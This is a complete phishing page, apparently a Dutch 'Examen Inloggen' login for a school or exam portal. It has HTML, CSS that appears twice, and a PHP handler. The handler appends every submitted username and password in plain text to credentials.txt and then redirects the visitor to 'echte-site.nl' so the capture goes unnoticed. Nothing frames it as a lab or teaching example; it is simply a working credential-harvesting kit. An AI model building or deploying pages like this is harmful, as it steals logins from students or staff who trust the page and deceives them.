<!DOCTYPE html>
<html lang="nl">
<head>
  <meta charset="UTF-8">
  <title>Examen Inloggen</title>
  <link rel="stylesheet" href="style.css">
</head>
<body>
  <div class="login-container">
    <img src="https://upload.wikimedia.org/wikipedia/commons/6/6a/JavaScript-logo.png" alt="School Logo" class="logo">
    <h2>Examen Inloggen</h2>
    <form action="login.php" method="POST">
      <input type="text" name="username" placeholder="Gebruikersnaam" required>
      <input type="password" name="password" placeholder="Wachtwoord" required>
      <button type="submit">Inloggen</button>
    </form>
  </div>
</body>
</html>
body {
  background: #f4f4f4;
  font-family: Arial, sans-serif;
}
.login-container {
  width: 300px;
  margin: 100px auto;
  background: #fff;
  padding: 32px;
  border-radius: 8px;
  box-shadow: 0 0 10px #aaa;
  text-align: center;
}
.logo {
  width: 80px;
  margin-bottom: 16px;
}
input {
  display: block;
  width: 90%;
  margin: 12px auto;
  padding: 10px;
  border-radius: 4px;
  border: 1px solid #ccc;
}
button {
  width: 100%;
  padding: 10px;
  background: #0072c6;
  color: #fff;
  border: none;
  border-radius: 4px;
  cursor: pointer;
}
body {
  background: #f4f4f4;
  font-family: Arial, sans-serif;
}
.login-container {
  width: 300px;
  margin: 100px auto;
  background: #fff;
  padding: 32px;
  border-radius: 8px;
  box-shadow: 0 0 10px #aaa;
  text-align: center;
}
.logo {
  width: 80px;
  margin-bottom: 16px;
}
input {
  display: block;
  width: 90%;
  margin: 12px auto;
  padding: 10px;
  border-radius: 4px;
  border: 1px solid #ccc;
}
button {
  width: 100%;
  padding: 10px;
  background: #0072c6;
  color: #fff;
  border: none;
  border-radius: 4px;
  cursor: pointer;
}
<?php
if(isset($_POST['username']) && isset($_POST['password'])) {
    $log = "Gebruiker: ".$_POST['username']." | Wachtwoord: ".$_POST['password']."\n";
    file_put_contents("credentials.txt", $log, FILE_APPEND);
    header("Location: https://echte-site.nl/");
    exit();
}
?>
